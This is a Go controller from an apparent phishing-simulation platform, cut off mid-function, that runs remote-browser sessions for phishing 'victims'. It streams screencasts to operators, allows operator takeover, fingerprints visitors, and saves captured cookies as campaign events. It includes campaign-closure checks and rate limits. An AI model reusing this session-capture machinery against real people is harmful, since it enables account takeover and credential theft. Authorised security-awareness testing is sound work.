package controller

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"image"
	"image/draw"
	"image/jpeg"
	"image/png"
	"io"
	"math"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"
	"unicode/utf8"

	"github.com/gin-gonic/gin"
	"github.com/go-rod/rod"
	"github.com/go-rod/rod/lib/proto"
	"github.com/google/uuid"
	"github.com/gorilla/websocket"
	"github.com/oapi-codegen/nullable"
	"github.com/phishingclub/phishingclub/cache"
	"github.com/phishingclub/phishingclub/data"
	"github.com/phishingclub/phishingclub/database"
	"github.com/phishingclub/phishingclub/ipdata"
	"github.com/phishingclub/phishingclub/model"
	"github.com/phishingclub/phishingclub/ratelimit"
	"github.com/phishingclub/phishingclub/remotebrowser"
	"github.com/phishingclub/phishingclub/repository"
	"github.com/phishingclub/phishingclub/service"
	"github.com/phishingclub/phishingclub/utils"
	"github.com/phishingclub/phishingclub/vo"
	"golang.org/x/time/rate"
)

// activeSession tracks every victim WebSocket session from the moment it connects.
// Pointer identity is used by CompareAndDelete so a newer session's entry
// is never removed by an older session's defer cleanup.
// browserPage is nil until the JS script calls newSession(); once set the session
// can be streamed to an admin via StreamLiveSession.
type activeSession struct {
	cancel          context.CancelFunc
	CampaignID      uuid.UUID
	RecipientID     uuid.UUID
	CRID            uuid.UUID
	CreatedAt       time.Time
	victimConnected atomic.Bool
	// isKeepAlive is set when the JS script calls s.keepAlive(), meaning the
	// browser is parked and available for operator takeover. A revisit from the
	// victim must not cancel this session.
	isKeepAlive atomic.Bool
	// isTest marks sessions created by the test runner (RunByID) so they are
	// excluded from the live session list shown to operators.
	isTest bool
	// pollTransport is set for sessions whose victim uses the HTTP polling
	// fallback instead of a WebSocket. nil for WebSocket sessions.
	pollTransport *pollVictimTransport
	// pollSID is the polling client's per page-load nonce, used to tell a reload
	// (which should start a fresh session) from the same page instance still
	// polling after the session ended (which should stop). Immutable after the
	// session is published, so it is read without a lock on the poll fast path.
	pollSID string
	// browserPage is set (non-nil) only after newSession() is called.
	browserPageMu sync.Mutex
	browserPage   *rod.Page
	// screencast broker: one Chrome screencast per target, ref-counted and shared by
	// the operator viewer and victim streams. Both derive their frames from the same
	// source, so a victim stream looks identical whether or not an operator is watching
	// (no operator-presence leak), and two captures never run on one target.
	scMu      sync.Mutex
	scTargets map[proto.TargetTargetID]*scTarget
}

// scFrame is the latest screencast frame for a target.
type scFrame struct {
	data       []byte
	devW, devH float64
}

// scTarget is one shared, ref-counted screencast keyed by Chrome target.
type scTarget struct {
	refs   int
	cancel context.CancelFunc
	latest atomic.Pointer[scFrame]
}

func (a *activeSession) GetCampaignID() uuid.UUID { return a.CampaignID }
func (a *activeSession) Cancel()                  { a.cancel() }
func (a *activeSession) IsKeepAlive() bool        { return a.isKeepAlive.Load() }

func (a *activeSession) getBrowserPage() *rod.Page {
	a.browserPageMu.Lock()
	defer a.browserPageMu.Unlock()
	return a.browserPage
}

func (a *activeSession) setBrowserPage(page *rod.Page) {
	a.browserPageMu.Lock()
	defer a.browserPageMu.Unlock()
	a.browserPage = page
}

// scAcquire ensures a single screencast is running on page's target and registers
// interest in it. get returns the latest frame (nil until the first arrives); release
// drops interest and stops the screencast when the last consumer leaves. Fixed params
// (native-resolution ceiling, quality 90) so every consumer sees identical frames
// regardless of who else is watching, this is what keeps a victim stream invariant to
// operator presence.
func (a *activeSession) scAcquire(page *rod.Page) (get func() *scFrame, release func()) {
	tid := page.TargetID
	a.scMu.Lock()
	if a.scTargets == nil {
		a.scTargets = map[proto.TargetTargetID]*scTarget{}
	}
	t := a.scTargets[tid]
	if t == nil {
		ctx, cancel := context.WithCancel(page.GetContext())
		t = &scTarget{cancel: cancel}
		a.scTargets[tid] = t
		go a.runScreencast(ctx, page, t)
	}
	t.refs++
	a.scMu.Unlock()

	get = func() *scFrame { return t.latest.Load() }
	var once sync.Once
	release = func() {
		once.Do(func() {
			a.scMu.Lock()
			t.refs--
			if t.refs <= 0 {
				t.cancel()
				delete(a.scTargets, tid)
			}
			a.scMu.Unlock()
		})
	}
	return get, release
}

// runScreencast drives one Chrome screencast, storing the latest frame until ctx is
// cancelled by the last release.
func (a *activeSession) runScreencast(ctx context.Context, page *rod.Page, t *scTarget) {
	p := page.Context(ctx)
	wait := p.EachEvent(func(e *proto.PageScreencastFrame) bool {
		// Ack immediately so Chrome keeps producing regardless of consumer speed.
		proto.PageScreencastFrameAck{SessionID: e.SessionID}.Call(p) //nolint:errcheck
		var dw, dh float64
		if e.Metadata != nil {
			dw, dh = e.Metadata.DeviceWidth, e.Metadata.DeviceHeight
		}
		t.latest.Store(&scFrame{data: e.Data, devW: dw, devH: dh})
		return false
	})
	// Foreground the tab so Chrome doesn't throttle its render pipeline.
	proto.TargetActivateTarget{TargetID: page.TargetID}.Call(page.Browser()) //nolint:errcheck
	q, w, h, n := 90, 3840, 2160, 1
	proto.PageStartScreencast{
		Format:        proto.PageStartScreencastFormatJpeg,
		Quality:       &q,
		MaxWidth:      &w,
		MaxHeight:     &h,
		EveryNthFrame: &n,
	}.Call(p) //nolint:errcheck
	proto.PageBringToFront{}.Call(p) //nolint:errcheck
	// Idle headless pages don't emit screencast frames until Chrome renders; nudge a
	// repaint if no frame has arrived shortly after start.
	go func() {
		tm := time.NewTimer(time.Second)
		defer tm.Stop()
		select {
		case <-ctx.Done():
			return
		case <-tm.C:
		}
		if t.latest.Load() == nil {
			proto.RuntimeEvaluate{Expression: "window.requestAnimationFrame(function(){void 0})"}.Call(p) //nolint:errcheck
		}
	}()
	wait()                                // blocks until ctx cancelled by the last release
	proto.PageStopScreencast{}.Call(page) //nolint:errcheck
}

// streamInfo tracks a named cropped stream started by s.stream(selector, name).
// originX/Y are the element's CSS-pixel top-left corner (for input coord mapping).
// scaleX/Y are JPEG pixels per CSS pixel, computed from the first frame received
// (may differ from 1.0 on HiDPI displays or when the viewport fits within maxWidth/maxHeight).
type streamInfo struct {
	mu      sync.RWMutex
	originX float64
	originY float64
	scaleX  float64
	scaleY  float64
	boxSet  bool // true once the first frame has been processed and scale is known
	cancel  context.CancelFunc
	maxFps  int
	quality int // JPEG re-encode quality for cropped frames (0 = use default 92)
}

func (s *streamInfo) setOrigin(x, y float64) {
	s.mu.Lock()
	s.originX, s.originY = x, y
	s.mu.Unlock()
}

func (s *streamInfo) setScale(sx, sy float64) {
	s.mu.Lock()
	s.scaleX, s.scaleY, s.boxSet = sx, sy, true
	s.mu.Unlock()
}

// getInputCoords maps victim canvas pixel coords (vx, vy) back to CDP CSS pixel coords.
func (s *streamInfo) getInputCoords(vx, vy float64) (float64, float64, bool) {
	s.mu.RLock()
	defer s.mu.RUnlock()
	if !s.boxSet || s.scaleX == 0 || s.scaleY == 0 {
		return 0, 0, false
	}
	return s.originX + vx/s.scaleX, s.originY + vy/s.scaleY, true
}

var RemoteBrowserColumnsMap = map[string]string{
	"name":       repository.ColumnRef(database.REMOTE_BROWSER_TABLE, "name"),
	"updated_at": repository.ColumnRef(database.REMOTE_BROWSER_TABLE, "updated_at"),
	"created_at": repository.ColumnRef(database.REMOTE_BROWSER_TABLE, "created_at"),
}

var wsUpgrader = websocket.Upgrader{
	CheckOrigin: func(r *http.Request) bool {
		origin := r.Header.Get("Origin")
		if origin == "" {
			return true // non-browser client (CLI, curl)
		}
		u, err := url.Parse(origin)
		if err != nil {
			return false
		}
		return u.Host == r.Host
	},
}

// victim message kinds, aliasing the gorilla WebSocket frame types so the
// transport abstraction and the WebSocket implementation agree on one value.
const (
	victimMsgText   = websocket.TextMessage
	victimMsgBinary = websocket.BinaryMessage
)

// errVictimTransportClosed is returned by Recv when the victim is gone.
var errVictimTransportClosed = fmt.Errorf("victim transport closed")

// victimTransport carries the victim session traffic. The WebSocket
// implementation wraps the upgraded connection; the polling implementation
// bridges short HTTP requests into the same session read/write loops. The read
// loop reads with Recv and the write paths use Send, so both transports inherit
// the same input validation and session handling.
type victimTransport interface {
	// Recv returns the next client message, or an error when the victim is gone.
	Recv() ([]byte, error)
	// Send delivers a message toward the victim. Safe for concurrent callers.
	Send(kind int, data []byte) error
	// CanStream reports whether binary screencast frames can be delivered. It is
	// false for polling, where live view is disabled.
	CanStream() bool
	// Done is closed when the victim is gone.
	Done() <-chan struct{}
	Close() error
}

// wsVictimTransport is the WebSocket transport. It serializes writes with its
// own mutex, which replaces the connection mutex the session core used before.
type wsVictimTransport struct {
	conn *websocket.Conn
	mu   sync.Mutex
	done <-chan struct{}
}

func newWSVictimTransport(conn *websocket.Conn, done <-chan struct{}) *wsVictimTransport {
	return &wsVictimTransport{conn: conn, done: done}
}

func (t *wsVictimTransport) Recv() ([]byte, error) {
	_, data, err := t.conn.ReadMessage()
	return data, err
}

func (t *wsVictimTransport) Send(kind int, data []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.conn.WriteMessage(kind, data)
}

func (t *wsVictimTransport) CanStream() bool       { return true }
func (t *wsVictimTransport) Done() <-chan struct{} { return t.done }
func (t *wsVictimTransport) Close() error          { return t.conn.Close() }

// pollOutboundMax bounds the control messages buffered for a polling victim.
// Polling carries only small JSON control messages (streaming is off), so
// overflow is not expected in normal use; dropping the oldest keeps a slow or
// absent poller from growing memory without bound.
const pollOutboundMax = 256

// pollIdleTimeout tears down a polling session after this much silence. The
// client poll cadence is not known to the server (it is a per page client
// setting), so this is a fixed generous value covering several missed polls even
// at the maximum client interval.
const pollIdleTimeout = 30 * time.Second

// pollEndedGrace keeps an ended polling session findable this long so a still
// polling client drains the final "closed" message and stops, instead of the
// entry vanishing and the next poll creating a fresh session. Must exceed the
// maximum client poll interval so at least one more poll lands.
const pollEndedGrace = 15 * time.Second

// pollVictimTransport bridges short HTTP poll requests into the session loops.
// POST bodies are pushed onto inbound; the session write paths append to the
// outbound buffer, which a GET drains.
type pollVictimTransport struct {
	inbound   chan []byte
	mu        sync.Mutex
	outbound  [][]byte
	done      chan struct{}
	closeOnce sync.Once
	lastPoll  atomic.Int64 // unix nanoseconds of the last drain
}

func newPollVictimTransport() *pollVictimTransport {
	t := &pollVictimTransport{
		inbound: make(chan []byte, 64),
		done:    make(chan struct{}),
	}
	t.lastPoll.Store(time.Now().UnixNano())
	return t
}

func (t *pollVictimTransport) Recv() ([]byte, error) {
	select {
	case msg := <-t.inbound:
		return msg, nil
	case <-t.done:
		return nil, errVictimTransportClosed
	}
}

func (t *pollVictimTransport) Send(kind int, data []byte) error {
	// Streaming never runs on the poll transport, so binary frames are not
	// expected; drop them rather than buffering video.
	if kind != victimMsgText {
		return nil
	}
	select {
	case <-t.done:
		return errVictimTransportClosed
	default:
	}
	cp := make([]byte, len(data))
	copy(cp, data)
	t.mu.Lock()
	t.outbound = append(t.outbound, cp)
	if len(t.outbound) > pollOutboundMax {
		t.outbound = t.outbound[len(t.outbound)-pollOutboundMax:]
	}
	t.mu.Unlock()
	return nil
}

func (t *pollVictimTransport) CanStream() bool       { return false }
func (t *pollVictimTransport) Done() <-chan struct{} { return t.done }

func (t *pollVictimTransport) Close() error {
	t.closeOnce.Do(func() { close(t.done) })
	return nil
}

// push delivers a client message into the session read loop. It drops the
// message if the inbound buffer is full or the transport is closed.
func (t *pollVictimTransport) push(msg []byte) {
	select {
	case <-t.done:
		return
	default:
	}
	select {
	case t.inbound <- msg:
	case <-t.done:
	default:
	}
}

// sendFinal appends a message regardless of the closed state, so a terminal
// "closed" can be queued for one last drain as the session is torn down.
func (t *pollVictimTransport) sendFinal(data []byte) {
	cp := make([]byte, len(data))
	copy(cp, data)
	t.mu.Lock()
	t.outbound = append(t.outbound, cp)
	t.mu.Unlock()
}

// drain returns and clears the buffered outbound messages and records a poll
// for idle detection.
func (t *pollVictimTransport) drain() [][]byte {
	t.lastPoll.Store(time.Now().UnixNano())
	t.mu.Lock()
	msgs := t.outbound
	t.outbound = nil
	t.mu.Unlock()
	return msgs
}

// watchIdle closes the transport when no poll has arrived within timeout, which
// drives the session teardown path. A lingering session holds a live browser,
// so an absent victim must end it.
func (t *pollVictimTransport) watchIdle(ctx context.Context, timeout time.Duration) {
	tk := time.NewTicker(timeout / 2)
	defer tk.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.done:
			return
		case <-tk.C:
			last := time.Unix(0, t.lastPoll.Load())
			if time.Since(last) > timeout {
				t.Close()
				return
			}
		}
	}
}

// pollSessionCreateMu serializes poll session creation so two concurrent first
// requests for one recipient do not each spin up a session.
var pollSessionCreateMu sync.Mutex

// victimSessionStarts caps how often one recipient starts a remote browser
// session: six at once, then one every ten seconds. Every start launches a
// browser, and the browser of a replaced session lives on for a few seconds,
// so reconnecting in a loop would stack them up.
var victimSessionStarts = ratelimit.NewKeyRateLimiter(rate.Every(10*time.Second), 6, 10*time.Minute)

// framePollBatch length-prefixes each outbound message (4-byte big-endian length
// then bytes) so one poll response can carry several.
func framePollBatch(msgs [][]byte) []byte {
	if len(msgs) == 0 {
		return nil
	}
	var buf bytes.Buffer
	var lenb [4]byte
	for _, msg := range msgs {
		binary.BigEndian.PutUint32(lenb[:], uint32(len(msg)))
		buf.Write(lenb[:])
		buf.Write(msg)
	}
	return buf.Bytes()
}

// decodePollBatch splits a length-prefixed batch back into messages.
func decodePollBatch(data []byte) [][]byte {
	var msgs [][]byte
	for len(data) >= 4 {
		n := binary.BigEndian.Uint32(data[:4])
		data = data[4:]
		if int(n) > len(data) {
			break
		}
		msgs = append(msgs, data[:n])
		data = data[n:]
	}
	return msgs
}

func modelConfigToRunnerConfig(c nullable.Nullable[model.RemoteBrowserConfig]) remotebrowser.Config {
	cfg := remotebrowser.DefaultConfig()
	if mc, err := c.Get(); err == nil {
		if mc.Mode == "local" || mc.Mode == "remote" {
			cfg.Mode = mc.Mode
		}
		if cfg.Mode == "remote" {
			cfg.Remote = mc.Remote
		}
		cfg.Proxy = mc.Proxy
		cfg.Headless = mc.Headless
		if mc.Timeout > 0 {
			cfg.Timeout = mc.Timeout
		}
		cfg.Lang = mc.Lang
		cfg.ExtraFlags = mc.ExtraFlags
		cfg.AllowInternal = mc.AllowInternal
	}
	return cfg
}

// RemoteBrowserController handles remote browser CRUD and live test runs.
type RemoteBrowserController struct {
	Common
	RemoteBrowserService        *service.RemoteBrowser
	RemoteBrowserRepository     *repository.RemoteBrowser
	CampaignRecipientRepository *repository.CampaignRecipient
	CampaignRepository          *repository.Campaign
	CampaignService             *service.Campaign
	// ScriptService runs saved Scripts in callable mode for the runScript
	// binding. Nil-safe: the binding throws when the feature is off.
	ScriptService *service.Script
	// ExecPath is the server-configured Chrome binary (from config.json).
	ExecPath string
	// Enabled mirrors config.RemoteBrowserServerConfig.Enabled. When false
	// every endpoint returns 404 and the feature is fully unavailable.
	Enabled bool
	IPTrust utils.IPTrust
}

// operatorStreamSessionCheckEvery is how often an operator websocket checks
// that the session it was opened with still holds, see endWithSession
const operatorStreamSessionCheckEvery = 15 * time.Second

// endWithSession checks every operatorStreamSessionCheckEvery that the
// session the operator opened a websocket with still holds (not logged out,
// expired by an expire all or a password change, past its max age, the user
// deleted, or for an API key the key changed), and when it does not, calls
// cancel and closes conn, which ends the stream. A failed check is logged and
// tried again on the next tick. It returns when ctx ends.
func (m *RemoteBrowserController) endWithSession(
	ctx context.Context,
	cancel context.CancelFunc,
	conn *websocket.Conn,
	session *model.Session,
	apiKey string,
) {
	if m.SessionService == nil {
		return
	}
	ticker := time.NewTicker(operatorStreamSessionCheckEvery)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			valid, err := m.SessionService.StillValid(ctx, session, apiKey)
			if err != nil {
				m.Logger.Warnw("failed to check the session of an operator stream", "error", err)
				continue
			}
			if !valid {
				m.Logger.Debugw("operator stream ended, its session ended")
				cancel()
				conn.Close()
				return
			}
		}
	}
}

func (m *RemoteBrowserController) isEnabled(g *gin.Context) bool {
	if !m.Enabled {
		g.AbortWithStatus(http.StatusNotFound)
		return false
	}
	return true
}

// Create creates a remote browser script.
func (m *RemoteBrowserController) Create(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	var req model.RemoteBrowser
	if ok := m.handleParseRequest(g, &req); !ok {
		return
	}
	id, err := m.RemoteBrowserService.Create(g.Request.Context(), session, &req)
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, map[string]string{"id": id.String()})
}

// GetOverview returns a lightweight list of remote browsers.
func (m *RemoteBrowserController) GetOverview(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	queryArgs, ok := m.handleQueryArgs(g)
	if !ok {
		return
	}
	queryArgs.DefaultSortByUpdatedAt()
	queryArgs.RemapOrderBy(RemoteBrowserColumnsMap)
	companyID := companyIDFromRequestQuery(g)

	result, err := m.RemoteBrowserService.GetAllOverview(
		companyID,
		g.Request.Context(),
		session,
		&repository.RemoteBrowserOption{QueryArgs: queryArgs},
	)
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, result)
}

// GetAll returns full remote browser records with pagination.
func (m *RemoteBrowserController) GetAll(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	queryArgs, ok := m.handleQueryArgs(g)
	if !ok {
		return
	}
	queryArgs.DefaultSortByUpdatedAt()
	queryArgs.RemapOrderBy(RemoteBrowserColumnsMap)
	companyID := companyIDFromRequestQuery(g)

	result, err := m.RemoteBrowserService.GetAll(
		g.Request.Context(),
		session,
		companyID,
		&repository.RemoteBrowserOption{QueryArgs: queryArgs},
	)
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, result)
}

// GetByID returns a single remote browser.
func (m *RemoteBrowserController) GetByID(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	id, ok := m.handleParseIDParam(g)
	if !ok {
		return
	}
	rb, err := m.RemoteBrowserService.GetByID(g.Request.Context(), session, id, &repository.RemoteBrowserOption{})
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, rb)
}

// UpdateByID updates a remote browser.
func (m *RemoteBrowserController) UpdateByID(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	id, ok := m.handleParseIDParam(g)
	if !ok {
		return
	}
	var req model.RemoteBrowser
	if ok := m.handleParseRequest(g, &req); !ok {
		return
	}
	err := m.RemoteBrowserService.UpdateByID(g.Request.Context(), session, id, &req)
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, map[string]string{"message": "Remote browser updated"})
}

// DeleteByID deletes a remote browser.
func (m *RemoteBrowserController) DeleteByID(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	id, ok := m.handleParseIDParam(g)
	if !ok {
		return
	}
	err := m.RemoteBrowserService.DeleteByID(g.Request.Context(), session, id)
	if ok := m.handleErrors(g, err); !ok {
		return
	}
	m.Response.OK(g, map[string]string{"message": "Remote browser deleted"})
}

// RunByID upgrades to WebSocket and executes the saved script, streaming
// RunEvents back in real time. The client may send {"type":"stop"} to abort.
func (m *RemoteBrowserController) RunByID(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	session, _, ok := m.handleSession(g)
	if !ok {
		return
	}
	id, ok := m.handleParseIDParam(g)
	if !ok {
		return
	}

	rb, err := m.RemoteBrowserService.GetByID(g.Request.Context(), session, id, &repository.RemoteBrowserOption{})
	if ok := m.handleErrors(g, err); !ok {
		return
	}

	cfg := modelConfigToRunnerConfig(rb.Config)

	conn, err := wsUpgrader.Upgrade(g.Writer, g.Request, nil)
	if err != nil {
		m.Logger.Warnw("websocket upgrade failed", "error", err)
		return
	}
	// the run starts a browser on the server and runs the saved script
	m.RemoteBrowserService.AuditRun(session, id)
	defer conn.Close()
	conn.SetReadLimit(64 * 1024)

	scriptVal, _ := rb.Script.Get()
	script := scriptVal.String()
	runner := remotebrowser.NewRunner(script, cfg)
	runner.ExecPath = m.ExecPath
	runner.Logger = m.Logger
	// wire runScript for the operator test run, scoped to the operator's company
	// context plus global scripts. When the feature is off RunCallable returns a
	// clear "scripts are not enabled" error.
	runScriptCompanyID := companyIDFromRequestQuery(g)
	runner.RunScript = func(name string, input map[string]interface{}) (map[string]interface{}, error) {
		return m.ScriptService.RunCallable(context.Background(), runScriptCompanyID, name, input)
	}

	ctx, cancel := context.WithCancel(g.Request.Context())
	defer cancel()
	// the run ends when the operator session ends
	go m.endWithSession(ctx, cancel, conn, session, g.Request.Header.Get(data.APIHeaderKey))

	// Register a synthetic activeSession so StreamLiveSession can stream this test run.
	// Key is the script UUID, which won't collide with victim crIDs (campaign-recipient UUIDs).
	sess := &activeSession{
		cancel:    cancel,
		CRID:      *id,
		CreatedAt: time.Now(),
		isTest:    true,
	}
	if prev, hadPrev := m.RemoteBrowserService.SwapSession(id.String(), sess); hadPrev {
		prev.Cancel()
	}
	defer m.RemoteBrowserService.CompareAndDeleteSession(id.String(), sess)

	// Forward BrowserCh into the session so StreamLiveSession sees a non-nil page.
	go func() {
		select {
		case page := <-runner.BrowserCh:
			sess.setBrowserPage(page)
		case <-ctx.Done():
		}
	}()

	// Tell the frontend the session ID to use for View/Control streaming.
	if sessionMsg, err := json.Marshal(map[string]string{"type": "session", "id": id.String()}); err == nil {
		conn.WriteMessage(websocket.TextMessage, sessionMsg) //nolint:errcheck
	}

	// Read loop: route {"type":"stop"} to cancel; {"event":"..","data":{}} to runner.Incoming.
	go func() {
		for {
			_, msg, err := conn.ReadMessage()
			if err != nil {
				cancel()
				return
			}
			var cmd struct {
				Type  string          `json:"type"`
				Event string          `json:"event"`
				Data  json.RawMessage `json:"data"`
			}
			if json.Unmarshal(msg, &cmd) != nil {
				continue
			}
			if cmd.Type == "stop" {
				cancel()
				return
			}
			if cmd.Event != "" {
				var data interface{}
				if len(cmd.Data) > 0 {
					json.Unmarshal(cmd.Data, &data) //nolint:errcheck
				}
				select {
				case runner.Incoming <- remotebrowser.IncomingMsg{Event: cmd.Event, Data: data}:
				default:
				}
			}
		}
	}()

	// Drain StreamCh, test runner doesn't serve cropped streams.
	go func() {
		for range runner.StreamCh {
		}
	}()

	// Run the script in a goroutine; Events channel is closed when done.
	go runner.Run(ctx) //nolint:errcheck

	// Write loop: forward every RunEvent to the WebSocket client.
	for evt := range runner.Events {
		data, err := json.Marshal(evt)
		if err != nil {
			continue
		}
		if err := conn.WriteMessage(websocket.TextMessage, data); err != nil {
			return
		}
	}
}

// ServeVictim is the public (no auth) WebSocket endpoint that victims connect to.
// The URL is /<seeded-ws-path>/:crID/:rbID where crID is the campaign recipient ID
// (the tracking token already embedded in the phishing page via {{.rID}}) and rbID
// is the remote browser script to run.
//
// The handler bridges victim WebSocket messages into the runner's Incoming channel and
// forwards runner events back to the victim. When the runner emits a "capture" event
// the cookies are saved as a CampaignEvent so they appear alongside AITM captures.
// buildRequestInfo captures the victim connection for the script's request()
// binding: the trusted proxy aware IP, its country and ASNs from the ipdata
// store, the JA4 fingerprint, and the request headers.
func (m *RemoteBrowserController) buildRequestInfo(g *gin.Context) *remotebrowser.RequestInfo {
	ip := utils.ExtractClientIP(g.Request, m.IPTrust)
	if host, _, err := net.SplitHostPort(ip); err == nil {
		ip = host
	}
	// the JA4 fingerprint the server took from the connection, set on the
	// context by the route. It is never read from a header, a client can send
	// one. The key is written out because the middleware package imports
	// controller (import cycle).
	ja4 := g.GetString("ja4_fingerprint")
	info := &remotebrowser.RequestInfo{
		IP:             ip,
		JA4:            ja4,
		UserAgent:      g.Request.UserAgent(),
		AcceptLanguage: g.GetHeader("Accept-Language"),
		Headers:        map[string]string{},
	}
	for k := range g.Request.Header {
		info.Headers[strings.ToLower(k)] = g.Request.Header.Get(k)
	}
	if store := ipdata.Get(); store != nil {
		if country, ok := store.LookupCountry(ip); ok {
			info.Country = country
		}
		for _, a := range store.LookupASNDetails(ip) {
			info.ASNs = append(info.ASNs, remotebrowser.RequestASN{Number: a.ASN, Name: a.Name})
		}
	}
	return info
}

func (m *RemoteBrowserController) ServeVictim(g *gin.Context) {
	if !m.isEnabled(g) {
		return
	}
	crID, _, cr, rb, ok := m.resolveVictimSession(g)
	if !ok {
		return
	}
	// a send of an anonymous program that lost its person link after the
	// identity retention keeps working links, but the remote browser drives a
	// live session on the real person and can not be stripped of identity, so
	// it is never run for such a send. a clean expired page is served instead.
	if m.serveExpiredIfUnlinked(g, cr) {
		return
	}
	if m.refuseIfCampaignClosed(g, cr) {
		return
	}
	campaignID, err1 := cr.CampaignID.Get()
	recipientID, err2 := cr.RecipientID.Get()
	if err1 != nil || err2 != nil {
		g.AbortWithStatus(http.StatusInternalServerError)
		return
	}

	if !victimSessionStarts.Allow(crID.String()) {
		g.AbortWithStatus(http.StatusTooManyRequests)
		return
	}

	conn, err := wsUpgrader.Upgrade(g.Writer, g.Request, nil)
	if err != nil {
		return
	}
	defer conn.Close()
	conn.SetReadLimit(64 * 1024)

	// Use a background context for the runner so the victim's HTTP connection
	// closing (which cancels g.Request.Context()) does not kill a keepAlive
	// session. The session lifetime is controlled explicitly via cancel().
	ctx, cancel := context.WithCancel(context.Background())
	sess := &activeSession{
		cancel:      cancel,
		CampaignID:  campaignID,
		RecipientID: recipientID,
		CRID:        crID,
		CreatedAt:   time.Now(),
	}
	sess.victimConnected.Store(true)
	if !m.installSession(crID.String(), sess, cancel) {
		return
	}
	if m.endIfClosedMeanwhile(cr, crID.String(), sess) {
		return
	}
	// The WebSocket transport blocks for the lifetime of the socket, so the core
	// runs inline here.
	transport := newWSVictimTransport(conn, g.Request.Context().Done())
	m.runVictimSession(ctx, g.Request, m.buildRequestInfo(g), transport, rb, sess)
}

// resolveVictimSession parses crID/rbID from the public victim URL, loads the
// campaign recipient and the remote browser script, and verifies the script
// belongs to the same company as the campaign. It writes a uniform 404 on any
// failure so the endpoint does not reveal which part was wrong. ok is false when
// the caller must stop.
func (m *RemoteBrowserController) resolveVictimSession(g *gin.Context) (uuid.UUID, uuid.UUID, *model.CampaignRecipient, *model.RemoteBrowser, bool) {
	fail := func() (uuid.UUID, uuid.UUID, *model.CampaignRecipient, *model.RemoteBrowser, bool) {
		g.AbortWithStatus(http.StatusNotFound)
		return uuid.UUID{}, uuid.UUID{}, nil, nil, false
	}
	crID, err := uuid.Parse(g.Param("crID"))
	if err != nil {
		return fail()
	}
	rbID, err := uuid.Parse(g.Param("rbID"))
	if err != nil {
		return fail()
	}
	// look up campaign recipient to get campaignID / recipientID for capture saving
	cr, err := m.CampaignRecipientRepository.GetByCampaignRecipientID(g.Request.Context(), &crID)
	if err != nil {
		return fail()
	}
	// look up remote browser script directly (no admin session on this public endpoint)
	rb, err := m.RemoteBrowserRepository.GetByID(g.Request.Context(), &rbID, &repository.RemoteBrowserOption{})
	if err != nil {
		return fail()
	}
	// verify the script belongs to the same company as the campaign. A script
	// with no company (nil) is global and usable by any campaign.
	if rbCompany, err := rb.CompanyID.Get(); err == nil {
		cid, cidErr := cr.CampaignID.Get()
		if cidErr != nil {
			return fail()
		}
		campaign, campErr := m.CampaignRepository.GetByID(g.Request.Context(), &cid, &repository.CampaignOption{})
		if campErr != nil {
			return fail()
		}
		campCompany, campCompanyErr := campaign.CompanyID.Get()
		if campCompanyErr != nil || campCompany != rbCompany {
			return fail()
		}
	}
	return crID, rbID, cr, rb, true
}

// refuseIfCampaignClosed writes the 404 of an unknown link when the campaign
// of the send is closed or can not be read, so no browser is started for it.
// The phishing server stops serving the lure of a closed campaign the same
// way. It returns true when the answer was written and the caller must stop.
func (m *RemoteBrowserController) refuseIfCampaignClosed(
	g *gin.Context,
	cr *model.CampaignRecipient,
) bool {
	if !m.campaignClosed(g.Request.Context(), cr) {
		return false
	}
	g.AbortWithStatus(http.StatusNotFound)
	return true
}

// campaignClosed reports whether the campaign of the send is closed or can
// not be read
func (m *RemoteBrowserController) campaignClosed(ctx context.Context, cr *model.CampaignRecipient) bool {
	cid, err := cr.CampaignID.Get()
	if err != nil {
		return true
	}
	campaign, err := m.CampaignRepository.GetByID(ctx, &cid, &repository.CampaignOption{})
	return err != nil || !campaign.IsActive()
}

// endIfClosedMeanwhile ends the new session when the campaign closed between
// the check and the store of the session. A close writes the close time first
// and ends the stored sessions after, so a session stored too late for that
// sees the close time here. Only the new session is ended, the others of the
// campaign are left to the close. The read does not use the context of the
// request, a victim that goes away must not make it fail. It returns true
// when the caller must stop.
func (m *RemoteBrowserController) endIfClosedMeanwhile(cr *model.CampaignRecipient, key string, sess *activeSession) bool {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	if !m.campaignClosed(ctx, cr) {
		return false
	}
	sess.Cancel()
	m.RemoteBrowserService.CompareAndDeleteSession(key, sess)
	return true
}

// serveExpiredIfUnlinked writes a clean 410 expired page when the send lost its
// person link after the identity retention of an anonymous program. It stores
// nothing and reads no identity. It returns true when the page was written and
// the caller must stop. Every other send gives false and goes on as before.
func (m *RemoteBrowserController) serveExpiredIfUnlinked(
	g *gin.Context,
	cr *model.CampaignRecipient,
) bool {
	if _, err := cr.RecipientID.Get(); err == nil {
		return false
	}
	if m.CampaignService == nil || m.CampaignService.ProgramService == nil {
		return false
	}
	cid, err := cr.CampaignID.Get()
	if err != nil {
		return false
	}
	campaign, err := m.CampaignRepository.GetByID(g.Request.Context(), &cid, &repository.CampaignOption{})
	if err != nil {
		return false
	}
	if _, ok := service.UnlinkedAnonymousProgramSend(
		g.Request.Context(),
